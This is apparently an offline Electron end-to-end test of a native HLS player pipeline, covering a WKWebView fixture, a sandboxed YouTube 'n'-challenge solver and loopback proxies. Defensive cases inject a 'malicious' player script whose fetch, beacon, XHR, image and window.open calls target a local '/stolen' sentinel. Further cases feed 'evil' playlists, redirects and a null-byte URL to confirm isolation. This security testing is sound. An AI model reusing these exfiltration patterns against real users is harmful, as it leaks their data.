// Offline end-to-end boundary probe: fixture WKWebView response -> existing
// single-source session -> test-only HLS resource loader -> native AVPlayer.
// The Google Video to loopback mapping is synthetic, not a production route.
const assert = require('node:assert/strict')
const { createServer, request: httpRequest } = require('node:http')
const { readFileSync } = require('node:fs')
const path = require('node:path')
const { app, BrowserWindow, ipcMain, session: electronSession } = require('electron')
const { createNativeSingleSourceSession } = require('../../src/main/nativeSingleSourceSession.cjs')
const { createNativePlaybackBroker } = require('../../src/main/nativePlaybackBroker.cjs')
const { solveHlsN } = require('../../src/main/nativeHlsNSolver.cjs')
const { resolveWebKitHls, playerScriptUrl } = require('../../src/main/nativeWebHlsResolver.cjs')
const { createSandboxedHlsSolver } = require('../../src/main/nativeHlsSolverSandbox.cjs')
const { createWebHlsFixtureSession } = require('../../src/main/nativeWebHlsFixtureSession.cjs')
const { createAnonymousHlsTransport } = require('../../src/main/nativeHlsTransportExperiment.cjs')
const webkit = require(path.resolve(process.env.NATIVE_WEBKIT_PROBE))
const native = require(path.resolve(process.env.NATIVE_PLAYER_PROBE))
const bytes = readFileSync(path.resolve(__dirname, '../fixtures/synthetic-playback/video.mp4'))
const audioBytes = readFileSync(path.resolve(__dirname, '../fixtures/synthetic-playback/audio.mp4'))
const id = 'abcdefghijk'
const fakeManifest = 'https://manifest.googlevideo.com/api/manifest/hls_playlist/synthetic?signature=fake'
const solverDir = path.resolve(__dirname, '../../src/renderer/helpers/player/tv-solver')
const solverScripts = ['meriyah-6.1.4.min.txt', 'astring-1.9.0.min.txt', 'yt.solver.core.txt'].map(name => readFileSync(path.join(solverDir, name), 'utf8'))
const fakePlayer = `(function(){function Box(url,s,sig){this.v={}} Box.prototype.set=function(k,v){this.v[k]=v};Box.prototype.get=function(k){return this.v[k]};Box.prototype.transform=function(){this.v.n=this.v.n.split('').reverse().join('')};function Factory(url,s,sig){var box=new Box();box.set("alr","yes");return box}var cfg={signatureTimestamp:12345001};}).call(this);`
const watchdog = setTimeout(() => { console.error('WebKit to AVPlayer fixture timed out'); app.exit(1) }, 90000)
let server, sentinel, win, sandboxSolver, loopbackSession
let fixtureCounts = () => ({})
function wait(ms) { return new Promise(resolve => setTimeout(resolve, ms)) }
async function waitFor(fn, label) {
  for (let i = 0; i < 200; i++) { if (await fn()) return; await wait(100) }
  throw Error(`Timed out at ${label}`)
}
app.on('window-all-closed', () => {})
app.whenReady().then(async () => {
  let playerRequests = 0, playlistRequests = 0, variantRequests = 0, mediaRequests = 0, audioPlaylistRequests = 0, audioRequests = 0
  let leakedCredentials = 0, sentinelRequests = 0, slowRequests = 0, slowClosed = 0
  fixtureCounts = () => ({ playerRequests, playlistRequests, variantRequests, mediaRequests, audioPlaylistRequests, audioRequests, leakedCredentials, sentinelRequests, slowRequests, slowClosed })
  sentinel = createServer((_req, res) => { sentinelRequests++; res.writeHead(200); res.end('unexpected') })
  await new Promise(resolve => sentinel.listen(0, '127.0.0.1', resolve))
  const blocked = `http://127.0.0.1:${sentinel.address().port}/stolen`
  const master = '#EXTM3U\n#EXT-X-VERSION:7\n#EXT-X-MEDIA:TYPE=AUDIO,GROUP-ID="audio",NAME="Synthetic",DEFAULT=YES,AUTOSELECT=YES,URI="/n/abcdef/audio.m3u8"\n#EXT-X-STREAM-INF:BANDWIDTH=100000,RESOLUTION=160x90,CODECS="avc1.42c00b,mp4a.40.2",AUDIO="audio"\n/n/abcdef/variant.m3u8\n'
  const mediaPlaylist = (file, data, initLength) => `#EXTM3U\n#EXT-X-VERSION:7\n#EXT-X-TARGETDURATION:30\n#EXT-X-MEDIA-SEQUENCE:0\n#EXT-X-MAP:URI="/n/abcdef/${file}",BYTERANGE="${initLength}@0"\n#EXTINF:30.000,\n#EXT-X-BYTERANGE:${data.length - initLength}@${initLength}\n/n/abcdef/${file}\n#EXT-X-ENDLIST\n`
  const variant = mediaPlaylist('media.mp4', bytes, 791)
  const audioVariant = mediaPlaylist('audio.mp4', audioBytes, 728)
  server = createServer((req, res) => {
    if (req.headers.cookie || req.headers.authorization) leakedCredentials++
    const u = new URL(req.url, 'http://127.0.0.1')
    if (u.pathname === '/watch') {
      res.writeHead(200, { 'Content-Type': 'text/html' })
      res.end('<script>window.ytcfg={get:()=>"https://www.youtube.com/s/player/deadbeef/player_es6/base.js"};fetch("/youtubei/v1/player",{method:"POST"}).catch(()=>{})</script>')
    } else if (u.pathname === '/youtubei/v1/player') {
      playerRequests++
      res.writeHead(200, { 'Content-Type': 'application/json' })
      res.end(JSON.stringify({ videoDetails: { videoId: id }, streamingData: { hlsManifestUrl: fakeManifest } }))
    } else if (u.pathname === '/player-script') {
      res.writeHead(200, { 'Content-Type': 'application/javascript' }); res.end(fakePlayer)
    } else if (u.pathname === '/fixture.m3u8') {
      playlistRequests++
      const mode = u.searchParams.get('mode')
      if (mode === 'redirect') { res.writeHead(302, { Location: blocked }); res.end(); return }
      if (mode === 'slow') {
        slowRequests++; res.writeHead(200, { 'Content-Type': 'application/vnd.apple.mpegurl' }); res.write('#EXTM3U\n')
        res.on('close', () => { slowClosed++ }); return
      }
      res.writeHead(200, { 'Content-Type': 'application/vnd.apple.mpegurl' })
      if (mode === 'evil') res.end(`#EXTM3U\n#EXT-X-STREAM-INF:BANDWIDTH=1000000\n${blocked}\n`)
      else if (mode === 'evil-attribute') res.end(`#EXTM3U\n#EXT-X-MAP:URI="${blocked}"\n#EXTINF:1,\n/n/abc/media.mp4\n`)
      else if (mode === 'oversized') res.end('#EXTM3U\n' + '#'.repeat(1024 * 1024 + 1))
      else res.end(mode === 'transport' ? master : (process.env.HLS_FIXTURE_SINGLE === '1' ? variant : master))
    } else if (u.pathname === '/n/fedcba/variant.m3u8' || u.pathname === '/n/fedcba/audio.m3u8') {
      const audio = u.pathname.endsWith('/audio.m3u8')
      if (audio) audioPlaylistRequests++; else variantRequests++
      res.writeHead(200, { 'Content-Type': 'application/vnd.apple.mpegurl' }); res.end(audio ? audioVariant : variant)
    } else if (u.pathname === '/n/fedcba/media.mp4' || u.pathname === '/n/fedcba/audio.mp4') {
      const audio = u.pathname.endsWith('/audio.mp4')
      const data = audio ? audioBytes : bytes
      if (audio) audioRequests++; else mediaRequests++
      const range = req.headers.range?.match(/^bytes=(\d+)-(\d*)$/)
      const start = range ? Number(range[1]) : 0
      const end = range && range[2] ? Math.min(Number(range[2]), data.length - 1) : data.length - 1
      if (start > end || start >= data.length) { res.writeHead(416); res.end(); return }
      res.writeHead(range ? 206 : 200, { 'Content-Type': audio ? 'audio/mp4' : 'video/mp4', 'Accept-Ranges': 'bytes', 'Content-Length': end - start + 1, ...(range ? { 'Content-Range': `bytes ${start}-${end}/${data.length}` } : {}) })
      res.end(data.subarray(start, end + 1))
    } else { res.writeHead(404); res.end() }
  })
  await new Promise(resolve => server.listen(0, '127.0.0.1', resolve))
  const base = `http://127.0.0.1:${server.address().port}`
  win = new BrowserWindow({ show: true, width: 640, height: 360, webPreferences: {
    sandbox: true, contextIsolation: true, nodeIntegration: false,
    preload: path.join(__dirname, 'native-ui-smoke-preload.cjs')
  } })
  await win.loadURL('data:text/html,<html><body><div id="app"></div><style>.nativeSurface{width:320px;height:180px}</style></body></html>')
  let loads = 0, extractionGeneration = 0, resolverRequests = 0, resolverStatus = 'not-started', mapping = null
  const loopbackCounts = { master: 0, script: 0, videoPlaylist: 0, audioPlaylist: 0, video: 0, audio: 0 }
  // The actual transport runs with mocked DNS and a strictly loopback HTTP
  // adapter. This cannot reach YouTube and does not test real TLS or DNS.
  const fixtureRoutes = new Map([
    [fakeManifest, ['master', '/fixture.m3u8?mode=transport']],
    [playerScriptUrl('deadbeef'), ['script', '/player-script']],
    ['https://manifest.googlevideo.com/n/fedcba/variant.m3u8', ['videoPlaylist', '/n/fedcba/variant.m3u8']],
    ['https://manifest.googlevideo.com/n/fedcba/audio.m3u8', ['audioPlaylist', '/n/fedcba/audio.m3u8']],
    ['https://manifest.googlevideo.com/n/fedcba/media.mp4', ['video', '/n/fedcba/media.mp4']],
    ['https://manifest.googlevideo.com/n/fedcba/audio.mp4', ['audio', '/n/fedcba/audio.mp4']]
  ])
  const transport = createAnonymousHlsTransport({
    lookup: async () => [{ address: '1.1.1.1', family: 4 }],
    request: (url, options, callback) => {
      const fixture = fixtureRoutes.get(url.href)
      if (!fixture) throw Error('unexpected fixture request')
      return httpRequest(`${base}${fixture[1]}`, { method: options.method, headers: options.headers, agent: false }, callback)
    }
  })
  async function fetchLoopbackFixture(url, options) {
    assert.equal(options.redirect, 'error'); assert.equal(options.credentials, 'omit')
    assert(!options.headers.Cookie && !options.headers.Authorization)
    const fixture = fixtureRoutes.get(url)
    if (!fixture) throw Error('unexpected fixture request')
    loopbackCounts[fixture[0]]++
    return transport(url, options)
  }
  sandboxSolver = createSandboxedHlsSolver({ BrowserWindow, session: electronSession, scripts: solverScripts })
  const session = createNativeSingleSourceSession({
    resolve: async (videoId, { signal }) => {
      const generation = ++extractionGeneration
      const result = await resolveWebKitHls(videoId, {
        signal, solve: sandboxSolver.solve,
        extract: async (_videoId, options) => {
          webkit.start(videoId, `${base}/watch?v=${videoId}`, true)
          try {
            await waitFor(() => options.signal.aborted || webkit.snapshot().status !== 'waiting', 'extract')
            if (options.signal.aborted) throw Error('cancelled')
            const candidate = webkit.snapshot()
            if (candidate.status !== 'found') throw Error('fixture unavailable')
            return candidate
          } finally { if (generation === extractionGeneration) webkit.stop() }
        },
        // Never contact the real domains: the fake signed manifest and player
        // script are mapped to deterministic in-memory fixture responses.
        fetch: async (url, options) => {
          resolverRequests++
          assert.equal(options.credentials, 'omit'); assert.equal(options.redirect, 'error')
          if (url === fakeManifest) return new Response(master)
          if (url === playerScriptUrl('deadbeef')) return new Response(fakePlayer)
          throw Error('unexpected synthetic request')
        }
      })
      resolverStatus = result.status
      if (result.status !== 'source-ready' || !result.mapping || signal.aborted || generation !== extractionGeneration) throw Error('synthetic HLS resolution unavailable')
      mapping = result.mapping
      return { manifestUrl: result.manifestUrl }
    },
    adapter: {
      attach: (handle, frame) => { const ok = native.attach(handle); native.setFrame(frame.x, frame.y, frame.width, frame.height); return ok },
      load: url => {
        assert.equal(url, fakeManifest); assert.equal(mapping?.unsolved, 'abcdef'); assert.equal(mapping?.solved, 'fedcba'); loads++
        native.loadFixtureProxy(`${base}/fixture.m3u8`, mapping.unsolved, mapping.solved)
      },
      destroy: () => native.destroy()
    }
  })
  const started = await session.start(id, win.getNativeWindowHandle(), { x: 20, y: 20, width: 320, height: 180 })
  assert.equal(started.status, 'source-set', `synthetic session start failed; resolver=${resolverStatus}; code=${started.code || 'none'}`)
  assert.equal(loads, 1); assert.equal(playerRequests, 1); assert.equal(resolverRequests, 2)
  await waitFor(() => native.snapshot().status === 1, 'player ready')
  await waitFor(() => native.snapshot().seconds > 1, 'player advancing')
  await waitFor(() => native.hasDecodedFrame(), 'decoded frame')
  native.seek(12)
  await waitFor(() => native.snapshot().seconds > 12.25, 'seek')
  native.pause(); await waitFor(() => native.snapshot().rate === 0, 'pause')
  assert.ok(playlistRequests > 0 && (process.env.HLS_FIXTURE_SINGLE === '1' || variantRequests > 0) && mediaRequests > 0, 'fixture playlists and media used the solved n')
  if (process.env.HLS_FIXTURE_SINGLE !== '1') await waitFor(() => audioPlaylistRequests > 0 && audioRequests > 0, 'separate audio requested')
  assert.equal(leakedCredentials, 0)
  const malicious = fakePlayer.replace("this.v.n=this.v.n.split('').reverse().join('')", `var attempt=fetch(${JSON.stringify(blocked)}).catch(()=>{});try{navigator.sendBeacon(${JSON.stringify(blocked)},'synthetic')}catch(e){};try{var request=new XMLHttpRequest();request.open('GET',${JSON.stringify(blocked)});request.send()}catch(e){};try{var image=new Image();image.src=${JSON.stringify(blocked)}}catch(e){};try{window.open(${JSON.stringify(blocked)})}catch(e){};this.v.n=typeof process==='undefined'&&typeof RTCPeerConnection==='undefined'&&typeof Worker==='undefined'&&typeof WebSocket==='undefined'&&typeof attempt.then==='function'?this.v.n.split('').reverse().join(''):'bad'`)
  const hostileResult = await solveHlsN({ master, masterUrl: fakeManifest, playerScript: malicious, solve: sandboxSolver.solve })
  assert.equal(hostileResult.status, 'solved', 'synthetic script executed without Node access')
  await wait(200)
  assert.equal(sentinelRequests, 0, 'solver renderer cannot contact an HTTP origin')
  const hanging = fakePlayer.replace("this.v.n=this.v.n.split('').reverse().join('')", "while(true){};this.v.n=this.v.n.split('').reverse().join('')")
  const timeoutSolver = createSandboxedHlsSolver({ BrowserWindow, session: electronSession, scripts: solverScripts, timeoutMs: 1500 })
  const input = { type: 'player', player: hanging, requests: [{ type: 'n', challenges: ['abcdef'] }] }
  try { await assert.rejects(timeoutSolver.solve(input), error => error.code === 'timeout') } finally { timeoutSolver.dispose() }
  session.stop(); assert.throws(() => native.snapshot(), /not attached/)
  assert.deepEqual(webkit.snapshot(), { status: 'idle' })
  // A second independent fixture case exercises the same single route with
  // the ordinary HTTP proxy. This is not a runtime fallback or source cycle.
  loopbackSession = createWebHlsFixtureSession({
    extract: async (videoId, options) => {
      const generation = ++extractionGeneration
      webkit.start(videoId, `${base}/watch?v=${videoId}`, true)
      try {
        await waitFor(() => options.signal.aborted || webkit.snapshot().status !== 'waiting', 'loopback extract')
        if (options.signal.aborted) throw Error('cancelled')
        const candidate = webkit.snapshot()
        if (candidate.status !== 'found') throw Error('fixture unavailable')
        return candidate
      } finally { if (generation === extractionGeneration) webkit.stop() }
    },
    fetch: fetchLoopbackFixture,
    solve: sandboxSolver.solve,
    adapter: {
      attach: (handle, frame) => { const ok = native.attach(handle); native.setFrame(frame.x, frame.y, frame.width, frame.height); return ok },
      loadLoopback: url => { loads++; native.loadExperimentalLoopback(url) },
      destroy: () => native.destroy()
    }
  })
  const broker = createNativePlaybackBroker({ session: loopbackSession, adapter: native,
    isAppUrl: url => url.startsWith('data:text/html,'), windowForSender: sender => BrowserWindow.fromWebContents(sender) })
  ipcMain.handle('native-test-start', (event, videoId, frame) => broker.start(event, videoId, frame))
  ipcMain.handle('native-test-stop', event => broker.stop(event))
  ipcMain.handle('native-test-control', (event, command, value) => broker.control(event, command, value))
  ipcMain.handle('native-test-snapshot', event => broker.snapshot(event))
  const call = script => win.webContents.executeJavaScript(script)
  const frame = '{x:20,y:20,width:320,height:180}'
  assert.deepEqual(await call(`window.ftElectron.startNativePlayer('invalid', ${frame})`), { status: 'invalid-input' })
  const uiFixture = process.env.HLS_UI_FIXTURE === '1'
  if (uiFixture) {
    const bundle = readFileSync(path.resolve(__dirname, '../../.cache/native-ui-smoke/renderer-integrated.js'), 'utf8')
    await call(bundle)
    await waitFor(() => call('window.nativeIntegratedSmoke.events.some(e => e[0] === "loaded")'), 'Vue component ready without metadata')
    assert.equal(await call('window.nativeIntegratedSmoke.events.some(e => e[0] === "metadata" || e[0] === "error")'), false)
  } else {
    const loopbackStarted = await call(`window.ftElectron.startNativePlayer('${id}', ${frame})`)
    assert.deepEqual(loopbackStarted, { status: 'source-set' }, 'no signed or loopback URL reaches the renderer')
  }
  assert.equal(loads, 2); assert.equal(playerRequests, 2); assert.equal(resolverRequests, 2)
  await waitFor(() => native.snapshot().status === 1, 'loopback player ready')
  assert.equal(native.snapshot().rate, 0, 'fixture source does not autoplay')
  if (uiFixture) await call('document.querySelector("button").click()')
  else assert.deepEqual(await call("window.ftElectron.controlNativePlayer('play')"), { status: 'ok' })
  await waitFor(() => native.snapshot().seconds > (uiFixture ? 7 : 1), 'loopback player advancing')
  await waitFor(() => native.hasDecodedFrame(), 'loopback decoded frame')
  assert.deepEqual(await call("window.ftElectron.controlNativePlayer('seek', 12)"), { status: 'ok' })
  await waitFor(() => native.snapshot().seconds > 12.25, 'loopback seek')
  if (uiFixture) {
    await waitFor(() => call('document.querySelector("button").getAttribute("aria-label") === "Pause"'), 'Vue playing state')
    await call('document.querySelector("button").click()')
  } else assert.deepEqual(await call("window.ftElectron.controlNativePlayer('pause')"), { status: 'ok' })
  await waitFor(() => native.snapshot().rate === 0, 'loopback pause')
  const state = await call('window.ftElectron.getNativePlayerSnapshot()')
  assert.equal(state.status, 'ok'); assert.equal(state.state.itemStatus, 1)
  assert(!JSON.stringify(state).includes('googlevideo') && !JSON.stringify(state).includes('127.0.0.1'))
  await waitFor(() => Object.values(loopbackCounts).every(value => value > 0), 'loopback separate audio and video')
  assert.equal(loopbackCounts.script, 1, 'only one player script request')
  if (uiFixture) {
    await call('window.nativeIntegratedSmoke.unmount()')
    await waitFor(() => { try { native.snapshot(); return false } catch { return true } }, 'Vue teardown')
  } else assert.deepEqual(await call('window.ftElectron.stopNativePlayer()'), { status: 'stopped' })
  loopbackSession = null; assert.throws(() => native.snapshot(), /not attached/)
  assert.deepEqual(await call("window.ftElectron.controlNativePlayer('play')"), { status: 'denied' })
  assert.equal(sentinelRequests, 0)
  assert.equal(native.attach(win.getNativeWindowHandle()), true)
  native.setFrame(20, 20, 320, 180)
  // Invalid loopback capabilities must be rejected before AVPlayer sees them.
  const token = 'a'.repeat(32), item = 'b'.repeat(32)
  for (const invalid of [
    `http://localhost:1234/v1/${token}/${item}/index.m3u8`,
    `http://127.0.0.1:1234/v1/${token}/${item}/index.m3u8?x=1`,
    `http://127.0.0.1:1234/v1/${token}/${item}/index.m3u8#x`,
    `http://user@127.0.0.1:1234/v1/${token}/${item}/index.m3u8`,
    `https://127.0.0.1:1234/v1/${token}/${item}/index.m3u8`,
    `http://127.0.0.1:1234/v1/${token}/${item}/indexXm3u8`,
    `http://127.0.0.1:1234/v1/${token}/${item}/index.m3u8\0ignored`,
    'http://127.0.0.1:1234/fixture.m3u8'
  ]) assert.throws(() => native.loadExperimentalLoopback(invalid), /Invalid experimental HLS source/)
  for (const invalid of ['https://example.invalid/fixture.m3u8', `${base}/elsewhere`, `http://user@127.0.0.1:${server.address().port}/fixture.m3u8`]) {
    assert.throws(() => native.loadFixtureProxy(invalid, '', ''), /Invalid fixture proxy input/)
  }
  assert.throws(() => native.loadFixtureProxy(`${base}/fixture.m3u8`, 'abc/', 'cba'), /Invalid fixture proxy input/)
  for (const mode of ['evil', 'evil-attribute', 'redirect', 'oversized']) {
    native.loadFixtureProxy(`${base}/fixture.m3u8?mode=${mode}`, '', '')
    await waitFor(() => native.snapshot().status === 2, `${mode} rejected`)
    assert.equal(sentinelRequests, 0, `${mode} must not contact another origin`)
  }
  native.loadFixtureProxy(`${base}/fixture.m3u8?mode=slow`, '', '')
  await waitFor(() => slowRequests > 0, 'slow request started')
  native.destroy()
  await waitFor(() => slowClosed > 0, 'slow request cancelled')
  assert.equal(sentinelRequests, 0); assert.equal(leakedCredentials, 0)
  sandboxSolver.dispose(); server.close(); sentinel.close(); win.destroy(); clearTimeout(watchdog)
  console.log('Offline WKWebView -> fixture HLS proxy -> AVPlayer, n rewrite, seek, isolation and cancellation passed')
  app.exit(0)
}).catch(error => {
  let diagnostic = {}
  try { diagnostic = { player: native.snapshot(), errors: native.fixturePlayerErrors(), proxy: native.fixtureProxyStats(), trace: native.fixtureProxyTrace(), requests: fixtureCounts() } } catch {}
  console.error(`WebKit to AVPlayer fixture failed: ${error.message}; fixture-diagnostic=${JSON.stringify(diagnostic)}`)
  try { sandboxSolver?.dispose(); webkit.stop(); loopbackSession?.stop(); native.destroy(); server?.close(); sentinel?.close(); win?.destroy() } catch {}
  clearTimeout(watchdog); app.exit(1)
})
